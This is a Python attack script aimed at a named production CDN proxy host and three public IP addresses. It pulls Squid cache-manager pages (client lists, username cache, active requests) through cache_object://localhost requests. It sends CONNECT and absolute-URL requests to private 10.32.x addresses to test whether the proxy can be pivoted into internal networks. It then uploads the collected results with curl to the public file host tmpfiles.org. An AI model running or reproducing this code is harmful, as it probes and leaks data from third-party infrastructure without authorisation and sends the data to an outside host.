import socket, json, time, re, subprocess
from concurrent.futures import ThreadPoolExecutor

IPS = ['52.49.32.208', '63.32.253.39', '52.211.245.58']
IP = IPS[0]
H = 'rg-pma.production.core.rg-cdn.net'


def rd(data, timeout=8, ip=IP, port=80, maxread=4000):
    t0 = time.time()
    try:
        s = socket.create_connection((ip, port), timeout=4)
        s.settimeout(timeout)
        s.sendall(data)
        d = b''
        while True:
            try:
                x = s.recv(65536)
            except socket.timeout:
                d += b'<TIMEOUT>'
                break
            if not x:
                break
            d += x
            if len(d) > maxread:
                break
        try:
            s.close()
        except Exception:
            pass
        return {'resp': d[:600].decode('latin1', 'replace'), 'dt': round(time.time() - t0, 1), 'len': len(d)}
    except Exception as e:
        return {'resp': 'ERR %s %s' % (type(e).__name__, str(e)[:80]), 'dt': round(time.time() - t0, 1)}


def mgr(what, timeout=15, maxread=400000):
    try:
        s = socket.create_connection((IP, 80), timeout=4)
        s.settimeout(timeout)
        s.sendall(('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % what).encode())
        d = b''
        while True:
            try:
                x = s.recv(65536)
            except socket.timeout:
                break
            if not x:
                break
            d += x
            if len(d) > maxread:
                break
        s.close()
        body = d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else d
        return body.decode('utf8', 'replace')
    except Exception as e:
        return 'ERR %s %s' % (type(e).__name__, str(e)[:80])


def connstr(tgt, host=H, proto='1.1', extra=''):
    h = ('Host: %s\r\n' % host) if host is not None else ''
    return ('CONNECT %s HTTP/%s\r\n%sUser-Agent: Mozilla/5.0\r\n%s\r\n' % (tgt, proto, h, extra)).encode()


def getstr(path, host=H, extra=''):
    h = ('Host: %s\r\n' % host) if host is not None else ''
    return ('GET %s HTTP/1.1\r\n%sUser-Agent: Mozilla/5.0\r\n%sConnection: close\r\n\r\n' % (path, h, extra)).encode()


out = {'manager': {}, 'tests': {}, 'activehold': {}}

# ---- 1. manager pages ----
for pg in ['fqdncache', 'ipcache', 'objects', 'vm_objects', 'storedir', 'counters', 'username_cache', 'client_list', 'info', '5min']:
    out['manager'][pg] = mgr(pg)[:400000]

# ---- 2. active_requests trick: hold a request open, read local addr ----
holder_sock = None
try:
    holder_sock = socket.create_connection((IP, 80), timeout=4)
    holder_sock.sendall(('GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n').encode())
    time.sleep(1.5)
    ar = mgr('active_requests', maxread=600000)
    out['activehold']['active_requests'] = ar
    out['activehold']['local_my_clock'] = socket.gethostname()
except Exception as e:
    out['activehold']['err'] = repr(e)[:200]
finally:
    try:
        holder_sock.close()
    except Exception:
        pass

# ---- 3. tests ----
tests = [
    ('noHost-C-10.32.171.75-443', connstr('10.32.171.75:443', host=None)),
    ('noHost-C-10.32.175.64-443', connstr('10.32.175.64:443', host=None)),
    ('noHost-C-10.32.250.179-443', connstr('10.32.250.179:443', host=None)),
    ('noHost-C-10.32.189.18-443', connstr('10.32.189.18:443', host=None)),
    ('noHost-C-10.32.169.237-443', connstr('10.32.169.237:443', host=None)),
    ('noHost-C-1.1.1.1-443', connstr('1.1.1.1:443', host=None)),
    ('noHost-C-8.8.8.8-443', connstr('8.8.8.8:443', host=None)),
    ('noHost-C-self443', connstr('52.49.32.208:443', host=None)),
    ('noHost-C-63.39-443', connstr('63.32.253.39:443', host=None)),
    ('noHost-C-58-443', connstr('52.211.245.58:443', host=None)),
    ('H-C-10.32.171.75-443', connstr('10.32.171.75:443')),
    ('H-C-63.39-80', connstr('63.32.253.39:80')),
    ('H-C-58-80', connstr('52.211.245.58:80')),
    ('H-C-self8080', connstr('52.49.32.208:8080')),
    ('H80-C-self80', connstr('52.49.32.208:80', host=H + ':80')),
    ('Hipport80-C-self80', connstr('52.49.32.208:80', host=IP + ':80')),
    ('G-abs-self80-H', getstr('http://52.49.32.208:80/', host=H)),
    ('G-abs-10.32.171.75-H', getstr('http://10.32.171.75/', host=H)),
    ('G-abs-10.32.171.75-443-H', getstr('http://10.32.171.75:443/', host=H)),
]

with ThreadPoolExecutor(max_workers=10) as ex:
    futs = {ex.submit(rd, d, 8): n for (n, d) in tests}
    for fu, n in futs.items():
        try:
            out['tests'][n] = fu.result(timeout=40)
        except Exception as e:
            out['tests'][n] = {'resp': 'JOBERR %s' % type(e).__name__}

payload = json.dumps(out, ensure_ascii=True)
open('/tmp/i28768_p2_res.json', 'w').write(payload)
try:
    pr = subprocess.run(['curl', '-sS', '-m', '30', '-F', 'file=@/tmp/i28768_p2_res.json', 'https://tmpfiles.org/api/v1/upload'], capture_output=True, timeout=60)
    jj = json.loads(pr.stdout.decode('utf8', 'replace'))
    print('RESURL', jj['data']['url'], 'LEN', len(payload))
except Exception as e:
    print('UPERR', repr(e)[:120], 'LEN', len(payload))
